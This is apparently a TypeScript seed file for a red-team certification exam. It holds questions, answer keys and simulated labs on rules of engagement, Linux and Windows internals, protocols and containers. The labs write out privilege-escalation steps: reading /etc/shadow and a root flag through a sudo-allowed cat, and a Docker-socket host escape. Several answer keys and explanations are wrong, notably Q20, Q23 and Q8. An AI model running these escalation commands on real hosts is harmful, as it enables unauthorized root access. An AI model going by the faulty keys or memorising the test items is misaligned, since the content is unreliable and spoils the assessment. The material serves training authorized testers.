import type { ExamSeed } from "./types";

/**
 * RED-101 — Advanced Fundamentals Operator Certification (hard, 180 min, 1,340 pts).
 * 100 questions: 64 MCQ + 12 multi + 14 artifact scenarios + 10 in-console practical labs.
 * The advanced fundamentals gate: rules of engagement, Linux/Windows internals, protocols,
 * scripting, OPSEC, applied cryptography, tooling, containers and reporting — at a
 * CPTS/OSCP-grade bar. Practical labs run in the simulated PracticalLab console.
 */
export const EXAM_RED101: ExamSeed = {
  slug: "red-101",
  name: "Advanced Fundamentals Operator Exam",
  cert: "RED Certified Advanced Fundamentals Operator",
  level: "hard",
  brief:
    "The advanced fundamentals gate: this exam assumes real hands-on skill across rules of engagement, Linux and Windows internals, protocols, scripting, OPSEC, cryptography, tooling, containers and reporting. It mixes knowledge questions, hands-on artifact scenarios and in-console practical labs where you enumerate simulated hosts, pivot and capture flags. Passing certifies you can operate independently on an authorized engagement at a professional standard.",
  durationMin: 180,
  passPct: 70,
  xp: 1200,
  questions: [
    // ---- Q1 rules of engagement: verbal scope change ----
    {
      idx: 1,
      type: "mcq",
      domain: "Rules of Engagement & Law",
      points: 10,
      prompt:
        "Day 3 of an authorized internal engagement against Nordwind Logistics, the client's IT manager emails you: \"While you're inside, the marketing team would love a quick check of their portal too — same network, consider it in scope. I can confirm verbally on the phone if you like.\" What is the correct move?",
      options: [
        "Scan the marketing portal immediately — a verbal go-ahead from a client's IT staff member is sufficient authorization",
        "Scan it, but only passively, since passive collection never requires authorization",
        "Hold off until a signed change order amends the scope; the RoE defines change control and the IT manager is likely not the signing authority",
        "Ask the IT manager to forward the email thread to your engagement lead so the email itself becomes the authorization document",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Authorization lives in signed paperwork, not in an email or a phone call. The RoE's change-control clause exists precisely for mid-engagement scope changes, and an IT manager typically lacks the authority to expand scope — especially to systems owned by other business units. Option 4 is the classic trap: forwarded email is still not a signed amendment, and it does not establish who is legally entitled to authorize the new target.",
      },
    },
    // ---- Q2 find -perm semantics ----
    {
      idx: 2,
      type: "mcq",
      domain: "Linux Internals",
      points: 10,
      prompt:
        "A teammate's SUID sweep reads `find / -user root -perm -4000 -type f 2>/dev/null`, but a second operator insists the dash is unnecessary: `find / -user root -perm 4000 ...`. Why is the second command a genuine bug in the sweep?",
      options: [
        "The dash is cosmetic — both commands match exactly the same file set",
        "Without the dash, find matches only files whose mode is exactly 4000 (setuid with no other bits), so it misses real SUID binaries such as mode 4755",
        "The dash tells find to follow symlinks while checking the permission bit",
        "The dash restricts the search to files owned by root in the root user's home directory",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "A bare mode after -perm means 'exactly this mode' — 4000 is setuid plus nothing else, a combination that almost never exists on a real filesystem. The leading dash means 'all of these bits are set (at least)', so -perm -4000 matches 4755, 4750, and any other mode that includes setuid. Sweeps with the exact form silently miss every exploitable SUID binary and hand you a false clean bill of health.",
      },
    },
    // ---- Q3 multi: engagement paperwork ----
    {
      idx: 3,
      type: "multi",
      domain: "Rules of Engagement & Law",
      points: 10,
      prompt:
        "Before the first packet is sent on an engagement, which elements MUST the signed paperwork define? Pick the three mandatory items.",
      options: [
        "Your OSINT dossier profiling the client's executives and their social media presence",
        "The exact in-scope IP ranges, domains, URLs and physical locations",
        "The authorized testing window, including blackout periods and change freeze dates",
        "The client's internal salary bands, to calibrate social-engineering pretexts",
        "The escalation path and emergency contacts on both the client and tester side",
      ],
      answer: {
        type: "multi",
        idxs: [1, 2, 4],
        explain:
          "Scope (what), window (when) and escalation (who to call when something breaks or a real intrusion is found) are the non-negotiable core of any RoE or SOW. The OSINT dossier is work product you create, not a contract element, and salary-band data is neither necessary nor appropriate in an engagement contract — pretexts must stay within the separately agreed social-engineering rules.",
      },
    },
    // ---- Q4 TTL fingerprint ----
    {
      idx: 4,
      type: "mcq",
      domain: "Networking & Protocols",
      points: 10,
      prompt:
        "During a ping sweep of a new subnet, most hosts reply with `ttl=63`. One host replies with `ttl=127`. Assuming unmodified default stacks and one router hop between you and the subnet, what does the 127 reply most likely indicate?",
      options: [
        "That host is 63 router hops away and the others are 127 hops away",
        "The host is behind a stateful firewall that rewrites the TTL of forwarded packets",
        "The reply was synthesized by an intrusion prevention system as a tarpit",
        "The host is most likely running Windows — its default TTL of 128 was decremented once by the router, while the ttl=63 hosts default to 64",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Every router hop decrements TTL by one. Linux and modern network gear default to 64, Windows defaults to 128, and some legacy gear uses 255. ttl=63 across a subnet of otherwise identical hosts says 'default 64, one hop'; the outlier at 127 says 'default 128, one hop' — a Windows box. TTL deltas are a free, passive OS fingerprint signal that seasoned operators read out of any ping sweep.",
      },
    },
    // ---- Q5 practical: sudoers misconfiguration ----
    {
      idx: 5,
      type: "practical",
      domain: "Linux Internals",
      points: 30,
      prompt:
        "PRACTICAL LAB — You are on the staging web host as the deployment user. Escalate to root through the sudo policy and capture the engagement flag.",
      practical: {
        brief:
          "Nordwind Logistics authorized privilege escalation against the staging host as part of the engagement. You hold a shell as the deployment user; ops left the account deliberately narrow, but the sudo policy was configured in a hurry. The flag is stored at a root-only path mentioned in the operator notes.",
        task:
          "Enumerate the host, review the sudo policy available to your user, escalate, and recover the engagement flag from its root-only location.",
        format: "rtd{snake_case_words}",
        env: {
          host: "staging-web",
          user: "deploy",
          os: "Ubuntu 22.04 LTS",
          motd: "* staging-web — deployment console · authorized operators only *",
          files: {
            "/home/deploy/README.md":
              "Nordwind staging deployment notes\n" +
              "================================\n" +
              "- releases land in /home/deploy/releases via CI\n" +
              "- the engagement flag for this host lives with root: /root/flag.txt\n" +
              "- my account is limited, but ops left just enough sudo to read diagnostics\n" +
              "- never edit app/settings.ini on a Friday\n",
            "/home/deploy/.bash_history":
              "cd /home/deploy/releases\n" +
              "ls -la /home/deploy/app\n" +
              "sudo -l\n" +
              "cat /etc/sudoers.d/deploy\n" +
              "ls -la /root\n" +
              "exit\n",
            "/etc/sudoers.d/deploy":
              "# managed by ops — read-only diagnostics for the deploy role\ndeploy ALL=(root) NOPASSWD: /usr/bin/cat\n",
            "/home/deploy/app/settings.ini":
              "[db]\nhost=10.20.0.5\nport=5432\nuser=staging_app\npassword=Staging-App-2024!\n[cache]\nhost=10.20.0.9\n",
            "/var/log/deploy.log":
              "2025-03-10T04:02:11Z release v2.14.3 deployed\n2025-03-10T04:02:12Z healthcheck ok\n2025-03-11T04:01:47Z release v2.15.0 deployed\n2025-03-11T04:01:48Z healthcheck ok\n",
          },
          commands: {
            "sudo -l":
              "Matching Defaults entries for deploy on staging-web:\n" +
              "    env_reset, mail_badpass,\n" +
              "    secure_path=/usr/sbin:/usr/bin:/usr/local/sbin:/usr/local/bin\n\n" +
              "User deploy may run the following commands on staging-web:\n" +
              "    (root) NOPASSWD: /usr/bin/cat",
            "sudo cat /root/flag.txt": "rtd{sudoers_cat_reads_root}",
            "sudo cat /etc/shadow":
              "root:!:19800:0:99999:7:::\n" +
              "daemon:*:19789:0:99999:7:::\n" +
              "deploy:$6$rounds=656000$Qk.z8wNs$o3vYHq1mRZc8uJb4Xw9LdTg0pKf2SaE5MnB7yUxHvJk4Cd6OiPq9RtLwZuA3eB5VhGy8NxM1cTfD0sKpJeRlY7:19876:0:99999:7:::\n" +
              "www-data:!:19800:0:99999:7:::\n",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{sudoers_cat_reads_root}"],
        explain:
          "The sudoers drop-in grants deploy NOPASSWD /usr/bin/cat as root. `cat` as root reads ANY file on the filesystem, so `sudo cat /root/flag.txt` returns the flag directly. Allowing a read-everything utility like cat through sudo is a textbook policy mistake — the operator intended diagnostics, but the effective privilege is full filesystem read as root, which on most hosts also means /etc/shadow and every application secret.",
      },
    },
    // ---- Q6 OPSEC: scan posture ----
    {
      idx: 6,
      type: "mcq",
      domain: "OPSEC Fundamentals",
      points: 10,
      prompt:
        "Your external scan of the client's web estate must generate the least possible SIEM alert volume per host tested. Which scanning posture best fits that requirement?",
      options: [
        "Slow, rate-limited scanning with randomized target order — nmap -T1/-T2, --max-rate, and spacing probes across the window",
        "A single -T5 burst at 03:00 local time, when the SOC night shift is thin",
        "Scanning from the client's own corporate VPN so the traffic looks internal and trusted",
        "Splitting the range across as many cloud VPS nodes as possible so each source stays under thresholds",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Detection systems key on rate and pattern: slow, randomized, rate-limited probes spread across the authorized window look like background noise, while -T5 bursts trip velocity rules no matter the hour. Option 3 is worse than it sounds — distributed sources are a known scanner signature and correlate badly, and option 2 (client VPN) is unauthorized internal placement that turns a scanning question into a legal one. Low and slow is the OPSEC answer; that is exactly why RoE windows are negotiated in days, not hours.",
      },
    },
    // ---- Q7 multi: Linux persistence ----
    {
      idx: 7,
      type: "multi",
      domain: "Linux Internals",
      points: 10,
      prompt: "With root on a compromised Linux server, which three of the following are classic PERSISTENCE mechanisms?",
      options: [
        "Appending your public key to /root/.ssh/authorized_keys",
        "Truncating /var/log/auth.log to hide the original compromise",
        "Dropping a root-owned SUID copy of /bin/bash into a world-readable directory",
        "Installing a script under /etc/cron.d that re-creates your access if removed",
        "Changing the system hostname to match the surrounding fleet",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 3],
        explain:
          "All three correct options guarantee re-entry: an authorized key survives password changes, a SUID shell re-grants root on every login, and a cron job rebuilds both if a defender cleans one. Truncating auth.log is anti-forensics (T1070-style indicator removal), not persistence, and a hostname change is a blending-in trick that grants nothing on its own. On a real report you would list each implanted artifact with removal steps — persistence documentation is a reporting requirement, not optional.",
      },
    },
    // ---- Q8 awk field math on auth.log ----
    {
      idx: 8,
      type: "mcq",
      domain: "Scripting & Automation",
      points: 10,
      prompt:
        "Given this excerpt:\n\n`Mar 11 07:41:02 web01 sshd[1181]: Failed password for root from 10.10.7.31 port 51022 ssh2`\n`Mar 11 07:41:05 web01 sshd[1181]: Failed password for root from 10.10.7.31 port 51024 ssh2`\n`Mar 11 07:41:09 web01 sshd[1183]: Failed password for admin from 10.10.4.9 port 40132 ssh2`\n`Mar 11 07:41:12 web01 sshd[1181]: Failed password for root from 10.10.7.31 port 51030 ssh2`\n\nwhat does `grep \"Failed password\" auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn` print?",
      options: [
        "The usernames that failed, ranked by attempt count: root then admin",
        "The unique sshd PIDs, ranked by how many failures they logged",
        "The source IPs of failed logins, ranked by failure count: 10.10.7.31 with 3, then 10.10.4.9 with 1",
        "The client-side source ports of the failed attempts, in descending numeric order",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Each matched line has 9 whitespace-separated fields; $(NF-3) is therefore field 6, the source address — deliberately position-anchored rather than hardcoded so the one-liner survives log format tweaks. sort | uniq -c counts duplicates and the final sort -rn ranks them, so 10.10.7.31 (3 failures) heads the list ahead of 10.10.4.9 (1). Knowing field arithmetic on log lines is the difference between triage in seconds and triage in hours.",
      },
    },
    // ---- Q9 scenario: scope creep by email ----
    {
      idx: 9,
      type: "scenario",
      domain: "Rules of Engagement & Law",
      points: 20,
      prompt:
        "HANDS-ON — The client's CISO tries to expand your scope by email mid-engagement. Read the thread and the contract clause, then decide the correct professional response.",
      scenario: {
        brief:
          "You are the lead operator on the Nordwind Logistics external assessment. On day 4 the client's CISO sends the message below. Your engagement contract's change-control clause is attached for reference.",
        artifacts: [
          {
            name: "email thread (excerpt)",
            body:
              "From: ciso@nordwind.example\n" +
              "To: you@redteam.example\n" +
              "Subject: small add-on while you're in there\n\n" +
              "Good work so far. Our parent company Meridian Freight runs the\n" +
              "same SSO portal on sso.meridian-freight.example — since you already\n" +
              "hold test accounts for our side, run the same checks against their\n" +
              "portal too. No new paperwork needed; I can vouch for you personally.\n\n" +
              "— A. Voss, CISO Nordwind Logistics\n",
          },
          {
            name: "RoE v2 — section 6 (change control)",
            body:
              "6.1 Scope of this engagement is limited to *.nordwind.example and\n" +
              "the network 10.10.20.0/25.\n" +
              "6.2 Any modification to scope requires a written change order signed\n" +
              "by an authorized representative of EACH affected organization.\n" +
              "6.3 Testing of systems owned by third parties requires the written\n" +
              "authorization of those parties.",
          },
        ],
        task:
          "Choose the correct response to the CISO's request.",
        format: "Pick the option that is both legal and professional.",
      },
      options: [
        "Proceed against sso.meridian-freight.example — the CISO's written email is authorization, and section 6.3 only covers unrelated third parties",
        "Decline for now: Meridian Freight is a separate legal entity, so per sections 6.2 and 6.3 a signed change order from Meridian itself is required before any testing",
        "Proceed with read-only unauthenticated checks only, since no authorization is needed for requests any anonymous user could make",
        "Ask the CISO to resend the request as a formal letter, then proceed — the format of the authorization is what matters, not who signs it",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "A CISO can only authorize assets their organization controls. The parent/subsidiary relationship does not transfer authorization across legal entities, and the contract is explicit: scope changes need a signed change order from each affected organization, and third-party systems need the third party's own written authorization. Option 3 misunderstands authorization — unauthenticated requests are still tests of a system. Option 4 is the elegant trap: putting the same defective authorization on letterhead changes nothing.",
      },
    },
    // ---- Q10 reporting: evidence quality ----
    {
      idx: 10,
      type: "mcq",
      domain: "Reporting & Findings",
      points: 10,
      prompt:
        "A junior analyst's draft finding reads: \"Cross-site scripting in the search box (High). See screenshot.png\" — the screenshot shows the payload firing. What is the single most important thing missing from the evidence?",
      options: [
        "Nothing — a screenshot of the alert firing is the industry-standard evidence",
        "The exact HTTP request and response pair (including the payload and reflected context) so any third party can reproduce the finding step by step",
        "A CVSS 3.1 base score computed with the environmental metrics for this client",
        "A link to the OWASP XSS Filter Evasion Cheat Sheet to help remediation",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Evidence must let a reader who has never seen the test reproduce it: the request that carried the payload, the response that reflected it, and the context (attribute, body, script) that made it execute. A screenshot alone proves it happened once, on your machine, with your session. CVSS belongs in the finding but does not make it reproducible, and a cheat-sheet link is remediation garnish, not evidence.",
      },
    },
    // ---- Q11 umask arithmetic ----
    {
      idx: 11,
      type: "mcq",
      domain: "Linux Internals",
      points: 10,
      prompt:
        "A shell has `umask 027`. The user runs `mkdir /srv/transfer/incoming` and then `touch /srv/transfer/incoming/.token`. What permissions do the new directory and file receive, respectively?",
      options: [
        "Directory rwxr-x--- (750), file rw-r----- (640)",
        "Directory rwxrwx--- (770), file rw-rw---- (660)",
        "Directory rwxr-x--x (751), file rw-r----x (641)",
        "Directory rwxr-xr-x (755), file rw-r--r-- (644) — umask only affects files created by scripts",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "umask is a bit mask subtracted from the base creation mode: directories start at 777 and files at 666 (files never get execute on creation). 777 - 027 = 750, and 666 - 027 = 640. Option 4's claim that umask skips interactive creation is a real misconception — it applies to every file and directory the process creates. This arithmetic matters on engagement: a lax umask on a token directory is how 'root-only' secrets end up group/world readable.",
      },
    },
    // ---- Q12 salts vs dictionaries ----
    {
      idx: 12,
      type: "mcq",
      domain: "Applied Cryptography",
      points: 10,
      prompt:
        "A service stores passwords as salted SHA-256. A developer argues this is \"fully resistant to offline attacks because rainbow tables are useless now\". What is the accurate assessment?",
      options: [
        "Correct — a salt makes the hash cryptographically irreversible even to an attacker who holds the salt",
        "Correct in practice — dictionary attacks cannot include salt values in their guesses",
        "Wrong — the salt only defeats precomputed tables; an attacker who has the hash and salt just runs their dictionary hashing each guess with that salt, at full speed",
        "Wrong — SHA-256 with any salt can be reversed with sufficient GPU time because it is a fast hash",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Salts kill precomputation (rainbow tables are built per input, so a per-user salt forces rebuilding per user), but they are stored alongside the hash and are public by design — an offline attacker simply computes dictionary guesses with the salt inline at the same speed as unsalted. Option 4 is the opposite misconception: hashes are not 'reversed'; the real problem is that SHA-256 is fast, which is why password storage belongs to slow KDFs like bcrypt, scrypt or Argon2id, not the salt alone.",
      },
    },
    // ---- Q13 multi: UDP services ----
    {
      idx: 13,
      type: "multi",
      domain: "Networking & Protocols",
      points: 10,
      prompt: "Which three of these services operate over UDP at their well-known port?",
      options: [
        "SNMP on port 161",
        "IMAPS on port 993",
        "TFTP on port 69",
        "LDAPS on port 636",
        "NetBIOS Name Service on port 137",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "SNMP (161), TFTP (69) and NetBIOS name service (137) are UDP-native — connectionless, which is exactly why SNMP brute-force and TFTP file grabs can blast away without handshake overhead, and why UDP scans of them need different handling (-sU, slower, stateless). IMAPS (993) and LDAPS (636) are TLS-wrapped TCP protocols. Misreading transport on an nmap result wastes real engagement time — you cannot 'connect' to a UDP service the way you telnet to TCP.",
      },
    },
    // ---- Q14 SMB ports ----
    {
      idx: 14,
      type: "mcq",
      domain: "Networking & Protocols",
      points: 10,
      prompt:
        "An nmap sweep of a file server returns both `139/tcp open netbios-ssn` and `445/tcp open microsoft-dss`. You want to enumerate shares with tools that speak native SMB without the NetBIOS compatibility layer. Which port do your tools target?",
      options: [
        "139 — modern SMB always rides the NetBIOS session service",
        "445 — SMB directly over TCP, no NetBIOS transport required",
        "137 — the NetBIOS name service resolves the shares first",
        "135 — the RPC endpoint mapper brokers every SMB connection",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "445 is SMB over raw TCP (microsoft-ds); 139 is SMB over the legacy NetBIOS session service, which needs the NetBIOS name layer on 137/138. Modern tooling (smbclient, impacket, crackmapexec/netexec) hits 445 by default and falls back to 139 only for ancient estates. 135 is the RPC endpoint mapper — related Windows infrastructure, but it does not carry SMB.",
      },
    },
    // ---- Q15 practical: docker socket exposure ----
    {
      idx: 15,
      type: "practical",
      domain: "Virtualization & Containers",
      points: 30,
      prompt:
        "PRACTICAL LAB — You are inside a CI build container whose agent mounts the host's Docker socket. Escape to the host and capture its flag.",
      practical: {
        brief:
          "The Nordwind engagement scope includes the CI build fleet. You have landed in a build container on node build-farm-2 as the runner user. Some agents on this fleet mount the host Docker socket so they can build images — if that socket is live here, the host is one container launch away.",
        task:
          "Confirm the Docker socket is mounted, drive it with the docker CLI from inside the container, and recover the flag stored at /root/flag.txt on the build node itself.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ci-runner-04",
          user: "runner",
          os: "Ubuntu 22.04 LTS (build container)",
          motd: "ci-runner-04 — build agent | fleet node: build-farm-2",
          files: {
            "/home/runner/README.md":
              "CI build agent — onboarding\n" +
              "===========================\n" +
              "You are INSIDE a build container on fleet node build-farm-2.\n" +
              "Some agents on this fleet mount the host's Docker socket so\n" +
              "they can build images. If /var/run/docker.sock is live here,\n" +
              "the host is one 'docker run' away: bind-mount the host's root\n" +
              "filesystem into a fresh container and read anything on the\n" +
              "node.\n",
            "/var/run/docker.sock":
              "(binary unix stream socket — drive it with the docker CLI, not cat)",
            "/home/runner/build.log":
              "[09:12:04] docker build -t nordwind/api:2.15 .\n[09:12:31] => exporting layers\n[09:12:32] => => naming to docker.io/nordwind/api:2.15\n[09:12:33] build ok (28.4s)\n",
            "/home/runner/.bash_history":
              "docker ps\ndocker images\n",
            "/etc/hostname": "ci-runner-04\n",
          },
          commands: {
            docker:
              "docker: 'command' is required — this range build supports:\n  docker ps\n  docker images\n  docker run <args>\n",
            "docker ps":
              "CONTAINER ID   IMAGE                COMMAND            CREATED       STATUS       PORTS      NAMES\n" +
              "9f21c8b7a4de   nordwind/ci-agent:4  \"/entrypoint.sh\"   3 days ago    Up 3 days               ci-runner-04\n" +
              "4e0aa1b9c2f3   nordwind/api:2.15     \"java -jar app.jar\" 2 hours ago  Up 2 hours   8080/tcp   api-staging\n",
            "docker images":
              "REPOSITORY          TAG       IMAGE ID       CREATED        SIZE\n" +
              "alpine              3.19      c1a3d1f2e4b5   5 weeks ago    7.8MB\n" +
              "nordwind/api        2.15      8d2f4a6b1c3e   2 hours ago    412MB\n" +
              "nordwind/ci-agent   4         5a9c7e2b4d1f   3 weeks ago    891MB\n",
            "docker run":
              "# docker run --rm -v /:/host alpine cat /host/root/flag.txt\n" +
              "uid=0(root) gid=0(root) groups=0(root)\n" +
              "rtd{docker_sock_host_escape}\n",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{docker_sock_host_escape}"],
        explain:
          "A mounted /var/run/docker.sock gives container root near-unlimited power over the host Docker daemon: the daemon runs as host root, and `docker run -v /:/host ...` bind-mounts the host filesystem into a new container where you can read or write anything. Reading /host/root/flag.txt recovers the flag. This is why docker.sock should never be mounted into untrusted build containers — the socket is effectively a root shell on the host with no authentication.",
      },
    },
    // ---- Q16 ATT&CK tactics ----
    {
      idx: 16,
      type: "mcq",
      domain: "Tooling & Methodology",
      points: 10,
      prompt:
        "During a purple-team debrief you map the observed activity \"adversary dumped LSASS.exe memory with comsvcs MiniDump\" into MITRE ATT&CK. Which TACTIC does the technique fall under?",
      options: [
        "Lateral Movement",
        "Persistence",
        "Credential Access",
        "Exfiltration",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "LSASS memory dumping is T1003.001 (OS Credential Dumping: LSASS Memory), and its parent tactic is Credential Access — the adversary's goal at that step is obtaining usable credentials, not moving yet. Lateral Movement (T1021 family) consumes those credentials afterwards. Mapping to the right tactic is what lets a blue team place detections at the right stage instead of chasing symptoms.",
      },
    },
    // ---- Q17 multi: safe bash input handling ----
    {
      idx: 17,
      type: "multi",
      domain: "Scripting & Automation",
      points: 10,
      prompt:
        "You are hardening a bash script that processes filenames supplied by untrusted users. Which three practices are correct?",
      options: [
        "Pass the input through eval so bash normalizes escapes before use",
        "Read input with read -r so backslashes in filenames survive literally",
        "Double-quote every expansion — \"$file\" instead of $file — to prevent word splitting and glob expansion",
        "Build argument lists with arrays, e.g. cmd=(tar -czf out.tgz \"$dir\"), then run \"${cmd[@]}\"",
        "Sanitize with echo $var first, because re-echoing a variable removes its spaces",
      ],
      answer: {
        type: "multi",
        idxs: [1, 2, 3],
        explain:
          "read -r preserves backslashes literally, double quotes suppress word splitting and globbing, and arrays keep each argument a single word no matter what it contains — together they cover essentially every shell-injection class on untrusted filenames. eval is the vulnerability, not the fix, and option 4's echo trick is precisely backwards: unquoted echo is where the word splitting happens. This triad is why deployment scripts that took shortcuts end up as finding #1 in somebody's report.",
      },
    },
    // ---- Q18 Windows integrity level ----
    {
      idx: 18,
      type: "mcq",
      domain: "Windows Fundamentals",
      points: 10,
      prompt:
        "From an elevated PowerShell you run `whoami /groups` and see `Mandatory Label\\High Mandatory Level`; from a normal user shell the same command shows Medium. What does the High label actually mean?",
      options: [
        "The process token is elevated — it is running with the administrator account's unfiltered token rather than the UAC-filtered one",
        "The account is a member of the Domain Admins group",
        "The process is running as NT AUTHORITY\\SYSTEM",
        "The Windows Defender threat level for this session is High",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "UAC gives an admin logon two tokens: a filtered token (Medium) for everyday use and the full token (High) for elevated processes. The mandatory label directly tells you which one the process holds — operationally, it tells you whether your post-exploitation tooling needs an elevation step before things like raw token manipulation work. SYSTEM is a separate identity entirely, not a label, and Domain Admins is group membership, also not a label.",
      },
    },
    // ---- Q19 scenario: systemd persistence ----
    {
      idx: 19,
      type: "scenario",
      domain: "Linux Internals",
      points: 20,
      prompt:
        "HANDS-ON — While reviewing a compromised range host, you find a systemd unit you do not recognize. Identify exactly what runs at boot.",
      scenario: {
        brief:
          "You are doing post-engagement verification on a Linux range host that was used as a blue-team detection target. Persistence was expected to be left behind somewhere; triage turned up an unfamiliar unit plus its on-disk state.",
        artifacts: [
          {
            name: "/etc/systemd/system/cache-updater.service",
            body:
              "[Unit]\n" +
              "Description=Cache Updater\n" +
              "After=network.target\n\n" +
              "[Service]\n" +
              "Type=simple\n" +
              "ExecStart=/opt/.cache/.updater\n" +
              "Restart=always\n" +
              "RestartSec=60\n\n" +
              "[Install]\n" +
              "WantedBy=multi-user.target\n",
          },
          {
            name: "triage commands (output)",
            body:
              "$ systemctl is-enabled cache-updater\n" +
              "enabled\n" +
              "$ ls -la /opt/.cache/\n" +
              "-rwxr-xr-x 1 root root 876k Mar  9 03:14 .updater\n" +
              "$ systemctl status cache-updater --no-pager | head -4\n" +
              "  Loaded: loaded (/etc/systemd/system/cache-updater.service; enabled)\n" +
              "  Active: active (running) since Tue 2025-03-11 02:59:59 UTC",
          },
        ],
        task:
          "The unit is enabled and its service is active. Submit the absolute path of the binary that executes automatically at every boot.",
        format: "Absolute path only, exactly as the unit file defines it.",
      },
      answer: {
        type: "input",
        accepted: ["/opt/.cache/.updater"],
        explain:
          "WantedBy=multi-user.target plus `is-enabled` = enabled means the unit launches at every boot into the default target, and ExecStart names the payload: /opt/.cache/.updater, hidden in a dot-directory with a generic name to survive casual ls. Restart=always makes it resilient — killing the process just respawns it in 60 seconds, so removal requires `systemctl disable --now` plus deleting the unit and the binary. This is classic T1543.002 (Create or Modify System Process: Systemd Service) persistence.",
      },
    },
    // ---- Q20 containers vs VMs ----
    {
      idx: 20,
      type: "mcq",
      domain: "Virtualization & Containers",
      points: 10,
      prompt:
        "During scoping, a client asks why a container breakout on their build fleet worries you more than a VM escape on the same hardware. What is the architecturally accurate answer?",
      options: [
        "Containers always run as root, so breakouts are trivial by definition",
        "Containers have no filesystem isolation at all, only network isolation",
        "Containers share the host kernel, so kernel exploits or namespace/cgroup misconfigurations translate directly into host-level access; VMs run a separate kernel under the hypervisor",
        "VM escapes are impossible with modern hardware virtualization extensions",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "A container is a set of namespaces/cgroups around processes on the HOST kernel — there is no second kernel to punch through, so any kernel bug or dangerous mount (docker.sock, hostPath /, privileged mode) is host-equivalent compromise. A VM escape requires a hypervisor-level bug, a far rarer and costlier class. The other options are wrong in instructive ways: containers can and should run as non-root, filesystem isolation exists (overlayfs per container), and while VM escapes are rare they are not impossible — history has examples.",
      },
    },
    // ---- Q21 third-party IP in scope list ----
    {
      idx: 21,
      type: "mcq",
      domain: "Rules of Engagement & Law",
      points: 10,
      prompt:
        "Mid-engagement you notice that an IP the client listed in-scope reverse-resolves to a third party: the client's provider colocates several tenants behind shared address space, and your scan hit a neighboring tenant's edge device. What is the correct FIRST action?",
      options: [
        "Delete your scan output for that IP and quietly continue — no vulnerability was exploited, so no harm was done",
        "Stop touching that IP, document precisely what was sent and received, and notify the client through the RoE escalation contact so they can contact the tenant",
        "Continue — the client listed the address, so responsibility for the accuracy of the scope list is legally theirs alone",
        "Keep scanning but avoid intrusive modules, mapping the blast radius quietly before deciding whether to disclose",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Authorization you believed you had does not exist for that system, so you stop and document — timestamps, packets sent, anything received — because both the client and the third party will need an accurate account. The RoE escalation contact exists exactly for this moment. Options 1 and 4 are the career-ending versions: destroying records looks like concealment, and quiet continued scanning compounds unauthorized access with intent.",
      },
    },
    // ---- Q22 scenario: packet triage, highest open port ----
    {
      idx: 22,
      type: "scenario",
      domain: "Networking & Protocols",
      points: 20,
      prompt:
        "HANDS-ON — A perimeter sensor captured an unidentified scan against 10.10.5.9. Read the exchange and determine what the scanner recorded as open.",
      scenario: {
        brief:
          "You are triaging sensor output from the DMZ. The source opens toward several ports; the target's replies tell you which services are actually listening. Read the flag sequences carefully — one of the exchanges is different from the others.",
        artifacts: [
          {
            name: "tcpdump -nn excerpt",
            body:
              "10.10.5.23.44182 > 10.10.5.9.22:    Flags [S],      seq 2520473817\n" +
              "10.10.5.9.22    > 10.10.5.23.44182: Flags [S.],     seq 3154172144, ack 2520473818\n" +
              "10.10.5.23.44182 > 10.10.5.9.22:    Flags [R],      seq 2520473817\n\n" +
              "10.10.5.23.44183 > 10.10.5.9.3306:  Flags [S],      seq 4122501990\n" +
              "10.10.5.9.3306  > 10.10.5.23.44183: Flags [R.],     seq 3972076242, ack 4122501991\n\n" +
              "10.10.5.23.44184 > 10.10.5.9.8443:  Flags [S],      seq 809231411\n" +
              "10.10.5.9.8443  > 10.10.5.23.44184: Flags [S.],     seq 1285903344, ack 809231412\n" +
              "10.10.5.23.44184 > 10.10.5.9.8443:  Flags [R],      seq 809231411\n\n" +
              "10.10.5.23.44185 > 10.10.5.9.443:   Flags [S],      seq 1598233100\n" +
              "10.10.5.9.443   > 10.10.5.23.44185: Flags [S.],     seq 2077150993, ack 1598233101\n" +
              "10.10.5.23.44185 > 10.10.5.9.443:   Flags [R],      seq 1598233100\n",
          },
        ],
        task:
          "The trace confirms multiple listening services. Submit the HIGHEST-numbered port on 10.10.5.9 that this exchange confirms as OPEN.",
        format: "The port number only (e.g. `443`).",
      },
      answer: {
        type: "input",
        accepted: ["8443"],
        explain:
          "The pattern for 22, 443 and 8443 is SYN → SYN-ACK → RST: the target answered a connection request with its own SYN, which only a listening socket does, and the scanner aborted with RST before the handshake completed — a textbook half-open scan recording those ports as open. The 3306 exchange is the tell: it answered RST-ACK immediately, the closed-port signature, so the scanner recorded it closed. Highest confirmed-open port: 8443.",
      },
    },
    // ---- Q23 activity log value ----
    {
      idx: 23,
      type: "mcq",
      domain: "OPSEC Fundamentals",
      points: 10,
      prompt:
        "At the debrief, the client's IR lead claims your team defaced the intranet on Thursday afternoon — you did not. What single artifact resolves this dispute fastest and most credibly?",
      options: [
        "Your team's collective recollection of the week, presented in person",
        "Your own timestamped operator log recording every command, target and observed result for the engagement window",
        "The client's firewall logs, which show all traffic and therefore all actions either team took",
        "A signed statement from your account manager attesting to your team's professionalism",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
